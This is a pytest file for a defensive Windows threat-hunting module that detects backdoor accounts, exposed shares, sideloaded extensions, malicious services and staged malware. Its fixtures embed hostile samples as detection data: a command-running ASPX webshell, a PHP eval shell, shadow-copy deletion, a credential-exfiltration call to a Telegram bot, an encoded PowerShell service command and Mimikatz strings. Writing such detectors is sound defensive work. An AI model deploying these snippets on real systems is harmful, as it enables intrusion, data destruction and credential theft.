import hashlib
import json
import sys
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.modules import surface_hunt  # noqa: E402


def test_audit_accounts_and_shares_flags_hidden_admin_and_root_share_locale_independent():
    # Simulate localized Turkish Windows where S-1-5-32-544 resolves to "Yöneticiler"
    def fake_resolve_sid(sid: str):
        if sid == "S-1-5-32-544":
            return "Yöneticiler"
        if sid == "S-1-5-32-555":
            return "Uzak Masaüstü Kullanıcıları"
        return None

    def fake_group_members(group_name: str):
        if group_name == "Yöneticiler":
            return {"administrator", "alice", "support$"}
        if group_name == "Uzak Masaüstü Kullanıcıları":
            return {"alice", "support$"}
        return set()

    fake_users = [
        # Normal built-in Administrator (should not alert)
        {
            "username": "Administrator",
            "enabled": True,
            "password_never_expires": True,
            "last_logon": "2026-11-24 10:00:00 UTC",
            "num_logons": 12,
            "rid": 500,
        },
        # Normal active user in Administrators with logon history (should not alert)
        {
            "username": "alice",
            "enabled": True,
            "password_never_expires": False,
            "last_logon": "2026-11-25 08:30:00 UTC",
            "num_logons": 45,
            "rid": 1001,
        },
        # Disabled Guest account (should not alert)
        {
            "username": "Guest",
            "enabled": False,
            "password_never_expires": False,
            "last_logon": "Never",
            "num_logons": 0,
            "rid": 501,
        },
        # Hidden backdoor admin ending with '$' (MUST flag High, T1136.001)
        {
            "username": "support$",
            "enabled": True,
            "password_never_expires": True,
            "last_logon": "Never",
            "num_logons": 0,
            "rid": 1009,
        },
    ]

    fake_shares = [
        # Default admin shares (MUST produce zero alerts)
        {"name": "ADMIN$", "path": r"C:\Windows", "remark": "Remote Admin"},
        {"name": "C$", "path": "C:\\", "remark": "Default share"},
        {"name": "D$", "path": "D:\\", "remark": "Default share"},
        {"name": "IPC$", "path": "", "remark": "Remote IPC"},
        {"name": "print$", "path": r"C:\Windows\system32\spool\drivers", "remark": "Printer Drivers"},
        # Safe custom share (should not alert)
        {"name": "TeamDocs", "path": r"D:\Shared\TeamDocs", "remark": "Documents"},
        # Dangerous root drive custom share (MUST flag High, T1021.002)
        {"name": "RootExpose", "path": "C:\\", "remark": "All C drive"},
    ]

    progress_events = []
    findings, inv = surface_hunt.audit_accounts_and_shares(
        progress_callback=lambda p, k, d: progress_events.append((p, k, d)),
        enum_users_fn=lambda: fake_users,
        resolve_sid_fn=fake_resolve_sid,
        enum_group_members_fn=fake_group_members,
        enum_shares_fn=lambda: fake_shares,
    )

    assert inv["admin_group_name"] == "Yöneticiler"
    assert inv["suspicious_accounts_count"] == 1
    assert inv["suspicious_shares_count"] == 1
    assert len(findings) == 2
    assert any(k == "surface_accounts_shares" for _, k, _ in progress_events)

    acct_finding = next(f for f in findings if f.category == "Account Anomaly")
    assert acct_finding.severity == "High"
    assert acct_finding.process_name == "support$"
    assert "T1136.001" in acct_finding.mitre_techniques

    share_finding = next(f for f in findings if f.category == "SMB Share Anomaly")
    assert share_finding.severity == "High"
    assert share_finding.process_name == "RootExpose"
    assert "T1021.002" in share_finding.mitre_techniques


def test_audit_browser_extensions_flags_sideloaded_high_risk_and_ignores_verified_store(tmp_path):
    user_data = tmp_path / "Chrome" / "User Data"
    default_prof = user_data / "Default"
    ext_root = default_prof / "Extensions"

    # 1. Verified Web Store extension with <all_urls> & cookies -> ZERO alerts
    verified_ver = ext_root / "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" / "5.1.0_0"
    (verified_ver / "_metadata").mkdir(parents=True)
    (verified_ver / "_metadata" / "verified_contents.json").write_text("{}", encoding="utf-8")
    (verified_ver / "manifest.json").write_text(
        json.dumps(
            {
                "name": "Legit Password Manager",
                "version": "5.1.0",
                "permissions": ["storage", "cookies"],
                "host_permissions": ["<all_urls>"],
                "update_url": "https://clients2.google.com/service/update2/crx",
            }
        ),
        encoding="utf-8",
    )

    # 2. Sideloaded/unpacked extension (missing verified_contents.json + location=4) with cookies + <all_urls> -> High T1176
    evil_ver = ext_root / "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb" / "1.0.0_0"
    evil_ver.mkdir(parents=True)
    (evil_ver / "manifest.json").write_text(
        json.dumps(
            {
                "name": "Chrome Session Stealer",
                "version": "1.0.0",
                "permissions": ["cookies", "webRequest"],
                "host_permissions": ["<all_urls>"],
            }
        ),
        encoding="utf-8",
    )

    (default_prof / "Preferences").write_text(
        json.dumps(
            {
                "extensions": {
                    "settings": {
                        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa": {"location": 1, "from_webstore": True},
                        "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb": {"location": 4, "from_webstore": False},
                    }
                }
            }
        ),
        encoding="utf-8",
    )

    findings, inv = surface_hunt.audit_browser_extensions(
        chromium_roots=[("Chrome", str(user_data))],
        firefox_roots=[],
    )

    assert inv["total_extensions"] == 2
    assert inv["sideloaded_count"] == 1
    assert inv["suspicious_count"] == 1
    assert len(findings) == 1

    f = findings[0]
    assert f.severity == "High"
    assert f.category == "Browser Extension Anomaly"
    assert "Chrome Session Stealer" in f.process_name
    assert f.mitre_techniques == ["T1176"]


def test_audit_windows_services_flags_lolbin_servicedll_and_skips_clean_system32():
    fake_services = [
        # Clean Windows svchost service with System32 ServiceDll -> ZERO alerts
        {
            "name": "Dnscache",
            "image_path": r"%SystemRoot%\system32\svchost.exe -k NetworkService -p",
            "start": 2,
            "type": 32,
            "object_name": r"NT AUTHORITY\NetworkService",
            "service_dll": r"%SystemRoot%\System32\dnsrslvr.dll",
        },
        # Clean vendor service under Program Files -> ZERO alerts
        {
            "name": "CleanVendorAgent",
            "image_path": r'"C:\Program Files\VendorApp\agent.exe" --daemon',
            "start": 2,
            "type": 16,
            "object_name": "LocalSystem",
            "service_dll": "",
        },
        # Malicious service invoking cmd.exe /c -> High T1543.003
        {
            "name": "EvilCmdSvc",
            "image_path": r"cmd.exe /c powershell -enc SQBFAFgA",
            "start": 2,
            "type": 16,
            "object_name": "LocalSystem",
            "service_dll": "",
        },
        # Malicious svchost ServiceDll pointing to C:\Users\Public\evil.dll -> High T1543.003
        {
            "name": "StealthNetSvc",
            "image_path": r"C:\Windows\System32\svchost.exe -k netsvcs",
            "start": 2,
            "type": 32,
            "object_name": "LocalSystem",
            "service_dll": r"C:\Users\Public\evil.dll",
        },
        # Non-standard LocalSystem ProgramData service -> Medium T1543.003
        {
            "name": "MysteryPdSvc",
            "image_path": r"C:\ProgramData\custom_loader.exe",
            "start": 2,
            "type": 16,
            "object_name": "LocalSystem",
            "service_dll": "",
        },
    ]

    findings, persistence_entries, inv = surface_hunt.audit_windows_services(
        services_iter=fake_services
    )

    assert inv["total_services_audited"] == 5
    assert inv["suspicious_count"] == 3
    assert len(findings) == 3
    assert len(persistence_entries) == 3

    by_name = {f.process_name: f for f in findings}
    assert "Dnscache" not in by_name
    assert "CleanVendorAgent" not in by_name

    assert by_name["EvilCmdSvc"].severity == "High"
    assert by_name["EvilCmdSvc"].mitre_techniques == ["T1543.003"]

    assert by_name["StealthNetSvc"].severity == "High"
    assert "ServiceDll" in by_name["StealthNetSvc"].evidence
    assert by_name["StealthNetSvc"].mitre_techniques == ["T1543.003"]

    assert by_name["MysteryPdSvc"].severity == "Medium"
    assert by_name["MysteryPdSvc"].mitre_techniques == ["T1543.003"]


def test_scan_staging_signatures_detects_all_rules_and_respects_exclusions_and_size_cap(tmp_path):
    staging = tmp_path / "staging"
    staging.mkdir()

    # 1. Mimikatz PE
    mimi_bytes = b"MZ\x90\x00" + b"A" * 64 + b"sekurlsa::logonpasswords" + b"\x00gentilkiwi"
    mimi_file = staging / "dumper.exe"
    mimi_file.write_bytes(mimi_bytes)
    mimi_sha = hashlib.sha256(mimi_bytes).hexdigest()

    # 2. Webshell backdoor
    ws_file = staging / "shell.aspx"
    ws_file.write_bytes(b"<%@ Page Language='C#' %><% Process.Start(Request[\"cmd\"]); %>")

    # 3. Ransomware dropper script
    rw_file = staging / "encrypt.ps1"
    rw_file.write_bytes(b"vssadmin.exe delete shadows /all /quiet\nnet stop vss\n# your files have been encrypted")

    # 4. Infostealer script dropper
    st_file = staging / "stealer.ps1"
    st_file.write_bytes(b"$p = 'Login Data'; Invoke-RestMethod 'https://api.telegram.org/bot12345/sendDocument'")

    # 5. Benign script (only 1 harmless token -> ZERO alerts)
    benign_file = staging / "readme_helper.ps1"
    benign_file.write_bytes(b"Write-Output 'Hello World from Login Data docs'")

    # 6. Oversized file (> 10 MB cap -> MUST be skipped)
    oversized_file = staging / "huge.ps1"
    oversized_file.write_bytes(b"vssadmin delete shadows /all\nnet stop vss\n" + (b"X" * (1024 * 64)))

    # 7. Excluded directory (Windows Defender -> MUST be skipped)
    excl_dir = staging / "Windows Defender"
    excl_dir.mkdir()
    (excl_dir / "ignored.aspx").write_bytes(b"eval($_POST['x']);")

    findings, inv = surface_hunt.scan_staging_signatures(
        scan_targets=[(str(staging), 2)],
        max_file_bytes=4096,  # Small cap in test to verify > max_file_bytes skipping quickly
    )

    assert inv["match_count"] == 4
    rules_found = {m["rule"]: m for m in inv["matches"]}
    assert set(rules_found.keys()) == {
        "Mimikatz_Credential_Dumper",
        "Webshell_Backdoor",
        "Ransomware_Dropper_Script",
        "Infostealer_Script_Dropper",
    }
    assert rules_found["Mimikatz_Credential_Dumper"]["sha256"] == mimi_sha
    assert all(f.severity == "High" for f in findings)
    assert all(f.category == "Staging Signature Match" for f in findings)
    # Benign, oversized, and excluded-folder files must not appear
    matched_names = {m["file_name"] for m in inv["matches"]}
    assert "readme_helper.ps1" not in matched_names
    assert "huge.ps1" not in matched_names
    assert "ignored.aspx" not in matched_names


def test_inspect_surface_and_signatures_masks_windows_usernames(monkeypatch):
    from backend.schemas import AnomalyFinding

    fake_finding = AnomalyFinding(
        severity="High",
        category="Staging Signature Match",
        process_name="stealer.ps1",
        pid=None,
        reason="YARA-style signature 'Infostealer_Script_Dropper' matched",
        evidence=r"C:\Users\VictimZoe\Downloads\stealer.ps1 | SHA256: " + ("a" * 64),
        mitre_techniques=["T1555.003", "T1059"],
    )
    fake_inv = {
        "accounts_and_shares": {"total_users": 3, "custom_shares": [{"name": "Drop", "path": r"C:\Users\VictimZoe\Desktop", "remark": ""}]},
        "browser_extensions": {"total_extensions": 1, "extensions": [{"name": "Stealer", "path": r"C:\Users\VictimZoe\AppData\Local\Google\Chrome\ext"}]},
        "windows_services": {"total_services_audited": 10, "suspicious_services": []},
        "staging_signatures": {"files_scanned": 5, "match_count": 1, "matches": [{"rule": "Infostealer_Script_Dropper", "file_path": r"C:\Users\VictimZoe\Downloads\stealer.ps1"}]},
    }

    monkeypatch.setattr(
        surface_hunt,
        "run_surface_and_signature_hunt",
        lambda progress_callback=None: ([fake_finding], [], fake_inv),
    )

    result = surface_hunt.inspect_surface_and_signatures()
    serialized = json.dumps(result)
    assert "VictimZoe" not in serialized
    assert r"C:\Users\<REDACTED>\Downloads\stealer.ps1" in result["findings"][0]["evidence"]
    assert result["summary"]["total_findings"] == 1
    assert result["summary"]["signature_matches"] == 1
